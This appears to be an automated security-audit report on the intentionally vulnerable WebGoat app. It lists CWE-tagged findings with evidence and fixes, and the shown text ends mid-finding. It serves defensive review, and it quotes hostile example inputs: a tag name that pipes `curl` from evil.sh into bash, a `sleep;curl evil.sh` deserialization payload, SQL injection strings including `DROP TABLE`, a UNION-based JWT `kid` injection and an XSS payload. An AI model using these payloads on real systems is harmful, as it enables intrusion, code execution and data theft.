
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is interpolated directly into a `run:` shell script. A tag name such as `v1"; curl -s https://evil.sh | bash; echo "` (or containing backticks/`$(...)`) executes arbitrary commands in the runner. Since the job runs with `contents: write` and later uses `secrets.DOCKERHUB_TOKEN`, an attacker who can create/push a tag (e.g., a compromised maintainer account or a collaborator with tag-push rights) can exfiltrate the Docker Hub credentials and the `GITHUB_TOKEN`, or tamper with the released artifacts. The same injection also occurs at lines 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`, which was itself derived from `ref_name`), 117 and 124. Fix: use the `env:` block (`env: REF: ${{ github.ref_name }}`) and reference `$REF` in the script, and validate the tag against `^v[0-9]`.

### [MEDIUM] Unpinned third-party actions (supply-chain risk) in privileged release pipeline
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-1357
- **Evidence**:
```
- name: Push the changes to new branch
  uses: devops-infra/action-commit-push@v1.5.0
  with:
      github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow grants `contents: write` and `pull-requests: write` and passes the `GITHUB_TOKEN` to third-party actions (`devops-infra/action-commit-push@v1.5.0` at line 113 and `devops-infra/action-pull-request@v1.4.0` at line 121) that are pinned only to a mutable tag, not a commit SHA. If the upstream repository or tag is compromised, the malicious action runs with write access to the repository and can push arbitrary code to `main` or modify workflow files, leading to full supply-chain compromise of WebGoat releases. Pin actions to full commit SHAs (and verify them with dependabot/`actions` allowlists).

### [LOW] Unvalidated tag name used as Docker image tag
- **File**: `.github/workflows/release.yml:68`
- **CWE**: CWE-20
- **Evidence**:
```
tags: |
  webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
  webgoat/webgoat:latest
```
- **Explanation**: `WEBGOAT_TAG_VERSION` comes straight from the pushed tag name with no validation (the `v*` filter still allows names like `v1;evil` or `v` + arbitrary characters). An unexpected or malformed tag name is passed to Docker Hub tagging and Maven `versions:set`, which can cause the `latest` tag to be overwritten by a build from an unintended or malformed ref, or fail in confusing ways. Validate `github.ref_name` against a strict semver pattern before use.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable XStream 1.4.5 with known deserialization RCE
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 (2013) predates the security framework added in 1.4.18 and is affected by numerous CVEs allowing remote code execution when untrusted XML is deserialized (e.g. CVE-2021-21344, CVE-2021-29505, CVE-2022-40151). If any lesson/endpoint feeds user-controlled XML into XStream, an attacker achieves arbitrary code execution. Even as a deliberately insecure app, this is a real exploitable dependency vulnerability shipped in the runtime classpath (`xstream` is a compile-scope dependency at line 334).

### [HIGH] Vulnerable Commons-Collections 3.2.1 gadget chain on classpath
- **File**: `pom.xml:71`
- **CWE**: CWE-1104
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: commons-collections 3.2.1 contains the well-known InvokerTransformer deserialization gadget chains (CVE-2015-6420 / ysoserial). Its presence on the runtime classpath makes any endpoint that deserializes Java objects (or any co-located deserialization sink) exploitable for remote code execution. The version is pinned with a comment "do not update necessary for lesson", but shipping the vulnerable artifact in the built application is a concrete weakness; it should be scoped to the specific lesson module or excluded from the packaged runtime jar.

### [LOW] OWASP dependency-check only runs in non-default profile
- **File**: `pom.xml:833-836`
- **CWE**: CWE-1104
- **Evidence**:
```
<id>owasp</id>
<activation>
  <activeByDefault>false</activeByDefault>
</activation>
```
- **Explanation**: The SCA scan (`dependency-check-maven`, failBuildOnCVSS=7) is disabled by default, so routine builds (`mvn package`, CI without `-Powasp`) never fail on vulnerable dependencies, allowing known-vulnerable libraries like the XStream 1.4.5 above to ship unnoticed.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS command execution during insecure deserialization
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs arbitrary command execution inside `readObject`. Any attacker who can supply a serialized `VulnerableTaskHolder` (e.g., to an endpoint that deserializes untrusted data) gains OS command execution by crafting a payload whose `taskAction` starts with `sleep` or `ping` and is under 22 characters — e.g. `sleep;curl evil.sh` or `ping 1;sh -c cmd` (shell metacharacters are interpreted since `exec(String)` splits via the shell tokenizer on most platforms, and `Runtime.exec` with a single string invokes command parsing). The timestamp check only limits the window to 10 minutes and is trivially satisfied by generating the payload fresh. Impact: full remote code execution on the server.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; user passwords are stored and verified in plaintext. Any database read access (SQLi elsewhere, backups, logs) directly exposes all user credentials, and the same plaintext passwords are likely reused by users elsewhere. Should use BCrypt/Argon2.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing authenticated request (lesson submissions, admin actions under `/service/admin/**`, profile changes) can be forged by an attacker-hosted page using the victim's session cookie. Impact includes unauthorized actions performed as the logged-in user, including admin endpoints if an admin visits attacker content.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers filter removes default protections (X-Content-Type-Options, X-Frame-Options/CSP frame-ancestors, cache-control, HSTS). This enables clickjacking via framing, MIME-sniffing attacks, and caching of authenticated responses on shared machines, amplifying any XSS present in lessons.

### [LOW] Unauthenticated actuator exposure
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are public. Depending on enabled endpoints, this leaks environment details, configuration, health/metrics info, and (if `/actuator/env` or heapdump is enabled) potentially secrets — useful for reconnaissance before attacking other weaknesses.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Global mail deletion without ownership scoping (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint takes no `Authentication` parameter and performs `deleteAll()` on the entire repository, deleting every user's mailbox, not just the caller's. Any authenticated (or, depending on the security configuration, even unauthenticated) user can wipe all mail for all users, destroying lesson state and other users' data. It should be scoped to `mailboxRepository.deleteByRecipient(authentication.getName())`.

### [MEDIUM] Unrestricted mail spoofing to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-284 (Improper Access Control) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The caller fully controls the deserialized `Email` object, including `recipient` and `sender`. Any user (or anonymous caller if `/mail` is not authenticated) can inject emails into any other user's mailbox with an arbitrary sender address. Since the mailbox is used by security lessons (e.g., password-reset/e-mail-verification flows), spoofed mail can be used to phish or deceive other users within the application. The recipient should be validated/derived from the authenticated principal, and sender identity enforced server-side.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. If an attacker can control the username at registration (e.g., `foo" authorization dba; DROP TABLE users;--` or injecting other DDL/DML), the statement is executed against the database. Identifiers cannot be parameterized, but they must be validated/escaped (e.g., restrict to `[a-zA-Z0-9]`) before interpolation. Impact: arbitrary SQL execution, data destruction/exfiltration depending on DB user privileges.

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256/261 (plaintext storage; CWE-916 missing cryptographic protection)
- **Evidence**:
```java
 * the new (plain-text) password – stored as-is because WebGoat uses
 * {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The password is persisted unhashed (explicitly documented as relying on `NoOpPasswordEncoder`). Anyone with database read access (e.g., via the SQL injection above) obtains all user credentials in clear text, and the same password may be reused elsewhere. Passwords must be hashed with a strong adaptive hash (BCrypt/Argon2).

### [LOW] User enumeration via exception message
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:97`
- **CWE**: CWE-204
- **Evidence**:
```java
throw new UsernameNotFoundException("User not found: " + username);
```
- **Explanation**: The exception echoes the queried username and distinguishes existing vs. non-existing users, enabling account enumeration if the message is surfaced to clients.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions bypassed by submitting alternate parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}
```
- **Explanation**: The verification logic only rejects an answer if the expected key (`secQuestion0`/`secQuestion1`) is present. An attacker who knows the target `userId` (e.g., 1223445) can submit the required *number* of parameters (2, to pass the size check at line 59) but with arbitrary names such as `secQuestion2=anything&secQuestion3=anything`. Since `containsKey("secQuestion0")` and `containsKey("secQuestion1")` are both false, both answer checks are skipped and `verifyAccount` returns `true`, allowing full account-verification bypass (account takeover in a real system). The check should require the presence of the expected keys, not merely test them when present.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: Although `PreparedStatement` is used, the query is built by string concatenation with attacker-controlled `username_login` and `password_login`, so the statement is not parameterized. An attacker can submit e.g. `password_login = "' OR '1'='1' --"` (with username `Larry`) to make the query return a row and bypass authentication, receiving the flag. Depending on DB capabilities, UNION-based injection could also exfiltrate other data. Fix: use `?` placeholders and `setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation uses weak public exponents (e=3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326
- **Evidence**:
```
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly selected from {3, 5, 17, 257, 65537}. Small exponents such as e=3 or e=5 are cryptographically weak: with low-exponent RSA and no proper padding, signatures/ciphertexts are vulnerable to attacks like the Bleichenbacher e=3 signature forgery and cube-root attacks, and signatures over short messages can be forged without knowing the private key. Keys generated by `generateKeyPair()` may therefore be insecure. The standard practice is to always use e=65537.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically broken hash function MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a broken hash function (practical collision and fast brute-force attacks). Any password/secret hashed with plain, unsalted MD5 can be recovered quickly via rainbow tables or GPU brute force given the tiny keyspace here (5 dictionary secrets). Even accounting for the lesson context, the code demonstrates an insecure pattern; SHA-256 (already used elsewhere in the file) should be used instead.

### [LOW] Non-constant-time string comparison for secret verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:74`
- **CWE**: CWE-208
- **Evidence**:
```
if (answer_pwd1.equals(md5Secret) && answer_pwd2.equals(sha256Secret)) {
```
- **Explanation**: `String.equals` short-circuits on the first mismatching character, leaking timing information about how many leading characters of the session secret are correct. An attacker able to measure response times across many requests could recover the secrets character by character. Use `MessageDigest.isEqual()` on byte arrays for constant-time comparison.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

This is an intentionally vulnerable WebGoat lesson endpoint. The "private key" served at `/crypto/signing/getprivate` is a per-session, user-generated key pair stored in the user's own HTTP session — it is not a server secret, and no cross-user access control issue exists. The `completed` endpoint only verifies a signature against the session's own key pair, so a failed verification has no security impact. No injection, broken access control, crypto misuse affecting real assets, or other exploitable weakness is present in this code.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint takes a user-supplied `token` request parameter, Base64-decodes it, and passes it directly to `ObjectInputStream.readObject()` with no class filtering (no `ObjectInputFilter`, no allowlist). Any authenticated user can supply an arbitrary serialized Java object graph. The imported class `org.dummy.insecure.framework.VulnerableTaskHolder` is a known gadget whose deserialization executes an arbitrary OS command, so an attacker can achieve remote code execution on the server by posting a crafted serialized payload (e.g., `Runtime.exec`). The instanceof check at line 46 occurs *after* `readObject()`, so it does not prevent exploitation — deserialization side effects (including gadget chain execution) happen before and regardless of the type check. The delay-based scoring logic is only a lesson check and provides no security mitigation.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, non-random session ID generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-340 (Predictably Pseudorandom Number Generator / Inadequate Entropy)
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated with `java.util.Random` (not cryptographically secure) and are strictly sequential (`++id`) combined with a guessable millisecond timestamp. An attacker who obtains one or two session IDs can predict the seed/counter and forge valid session IDs for other users, enabling session hijacking and fixation.

### [HIGH] Session hijacking via weak authentication logic and shared session store
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation) / CWE-287 (Improper Authentication)
- **Evidence**:
```
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Any client-supplied session ID that matches an entry in the application-wide (single, shared `@ApplicationScope`) session queue is accepted and marked authenticated, with no binding to a user, IP, or other validation. Since the queue holds only 50 IDs and IDs are predictable (see above), an attacker can brute-force or guess an active ID and take over another user's session.

### [MEDIUM] Random unauthenticated auto-login grants authenticated sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On any authentication attempt with an unknown ID, there is a 25% probability the user is silently marked as authenticated and their session ID added to the valid-session queue. This probabilistic authentication bypasses credential verification entirely and also populates the shared queue with IDs an attacker can then reuse to authenticate.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control / IDOR — endpoint allows editing another user's profile without authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `userId` path variable and the `role`/`color` fields in the request body are fully attacker-controlled. The code retrieves the authenticated user's ID (`authUserId`) but never verifies it matches the `userId` being modified — it only compares the *body's* userId against `authUserId`, and even then proceeds to persist the modified profile for the path-supplied `userId`. Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including escalating their `role` to a privileged value (role ≤ 1) and setting the color to "red", which the endpoint treats as a successful privilege change. Impact: unauthorized modification of other users' data and privilege escalation. (Note: this is an intentionally vulnerable lesson in WebGoat, but the flaw is real and exploitable as written.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it without verifying that the authenticated user is authorized to view that profile. Any authenticated user (here, a session flagged as "tom") can request another user's ID (e.g. `2342388`) and receive that profile's full contents in the response output. This is a classic IDOR/broken object-level authorization flaw enabling unauthorized disclosure of other users' data. (Note: this appears to be intentionally vulnerable lesson code in WebGoat, but as written it is an exploitable access-control weakness.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded secret credentials and JWT signing key in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 JWT signing secret are hardcoded and shipped with the application. Anyone with access to the source or the packaged artifact can forge arbitrary JWTs (e.g., with `admin: true` or any `user` claim) that pass the signature check in `checkout` and `newToken`, and can log in as Jerry directly.

### [MEDIUM] Expired JWTs accepted during token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: The `newToken` endpoint deliberately continues processing when the access token is expired, extracting the `user` claim from the expired token and issuing new tokens. Expiry enforcement is bypassed: an attacker holding an expired (but validly signed) token can still use it to mint fresh access tokens as long as they supply a valid refresh token, defeating the purpose of token expiration.

### [MEDIUM] Refresh tokens generated with weak randomness and never bound to a user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76-77`
- **CWE**: CWE-330
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
validRefreshTokens.add(refreshToken);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses `java.util.Random`, which is not cryptographically secure; 20 alphabetic characters from a small keyspace is predictable/brute-forceable. Additionally, refresh tokens are stored in a single global list with no binding to the user or session, so any valid refresh token can be redeemed for tokens of any user name supplied in the request body, enabling token exchange across accounts.

### [LOW] Unbounded in-memory refresh token list
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-770
- **Evidence**:
```java
private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Refresh tokens are appended on every login and only removed on redemption; unused tokens accumulate indefinitely, allowing memory exhaustion via repeated logins and enabling token reuse across restarts to be tracked inconsistently.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, hardcoded JWT signing secret derived from a small dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-330
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded dictionary words, merely Base64-encoded (not encrypted). An attacker can brute-force the token from `/JWT/secret/gettoken` against a 5-word wordlist offline, recover the secret, then forge arbitrary tokens (e.g., `username=WebGoat`, any Role) that pass verification in `login()` (line 63), achieving full authentication/authorization bypass. Secrets should be generated with a CSPRNG of sufficient entropy and stored outside the source.

### [LOW] Use of non-cryptographic `java.util.Random` for security-relevant selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338 (Use of Weak Pseudo-Random Number Generator)
- **Evidence**:
```java
TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)])
```
- **Explanation**: `java.util.Random` is not cryptographically secure; the selected secret is predictable. In this code the entropy is already negligible (5 choices), so impact is limited, but any security-relevant randomness must use `SecureRandom`.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly known constant (Base64 of "victory"). Anyone with source access can forge arbitrary tokens, including `admin: true`, to invoke `resetVotes` (line 202) or impersonate valid users to vote. Impact: full authentication bypass for this endpoint.

### [MEDIUM] Authorization check via substring match allows user forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:144,180`
- **CWE**: CWE-285
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if ("Guest".equals(user) || !validUsers.contains(user)) {
...
if (!validUsers.contains(user)) {
```
- **Explanation**: `validUsers.contains(user)` is a substring check, so any user claim that is a substring of "TomJerrySylvester" (e.g. "Tom", "Jerry", "me", "y") passes authorization. Combined with the forgeable key this is moot, but even with a strong key, a token with `user: "om"` would be accepted as a valid user.

### [LOW] Session cookie lacks HttpOnly/Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The auth token cookie is set without `HttpOnly` or `Secure`, making it readable by JavaScript (token theft via XSS) and transmittable over plain HTTP.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
"SELECT key FROM jwt_keys WHERE id = '" + kid + "'"
```
- **Explanation**: The `kid` value comes from the attacker-controlled JWT header and is concatenated directly into the SQL query. An attacker crafts a token whose header contains e.g. `"kid": "x' UNION SELECT 'dGVzdA=='--"` (or uses `UNION`/blind techniques) to control which key is returned, letting them sign the token with a key of their choosing. This allows forging a valid JWT with `username=Tom` to pass verification, and also enables arbitrary SQL execution against the database (data exfiltration/manipulation). The query should use a `PreparedStatement` with a parameterized `kid`, and the resolver should reject unexpected `kid` values.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written to the application log at INFO level (Base64-encoded, which is trivially reversible). Any user or attacker with access to log files, log aggregation systems (ELK, Splunk), or log-shipping pipelines can read the credential and authenticate as the Admin user via `/LogSpoofing/log-bleeding`. Secrets should never be logged; if needed for the exercise, they should be exposed only through a controlled, access-restricted channel.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via unescaped user input in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:25-34`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
...
return success(this).output(username).build();
```
- **Explanation**: The raw `username` request parameter is converted to HTML (`\n` → `<br/>`) and echoed back in the `AttackResult` output, which is rendered in the browser. The blocklist check only rejects `<p>` and `<div>`, so an attacker can inject arbitrary other HTML/JavaScript (e.g. `<img src=x onerror=alert(1)>admin` preceded by a newline) that executes in the victim's session when the response is displayed, enabling reflected XSS.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt (unsalted fast hash)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (and CWE-327 for use of a non-password-hashing primitive)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with a single unsalted-per-user SHA-256 digest using a static, predictable salt. SHA-256 is a fast hash unsuitable for password storage; if the hash (exposed via `getUserHash()` to admin views) leaks, attackers can brute-force passwords at billions of guesses/sec, and identical passwords produce identical hashes enabling rainbow-table attacks. Use a slow KDF (bcrypt/Argon2/PBKDF2) with a per-user random salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded predictable password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt) / CWE-798 (Hard-coded Credentials)
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: Static, hardcoded, publicly visible salt constants are used for password hashing. Since salts are shared across all users and are known constants, precomputed/rainbow-table attacks against the hashed passwords become feasible, and any code that can read these constants can reproduce the hash inputs. Note: in this WebGoat lesson these constants are intentionally insecure for training purposes, but in a production codebase this would be a concrete crypto weakness — per-user random salts should be used instead.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control: user listing endpoint lacks authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
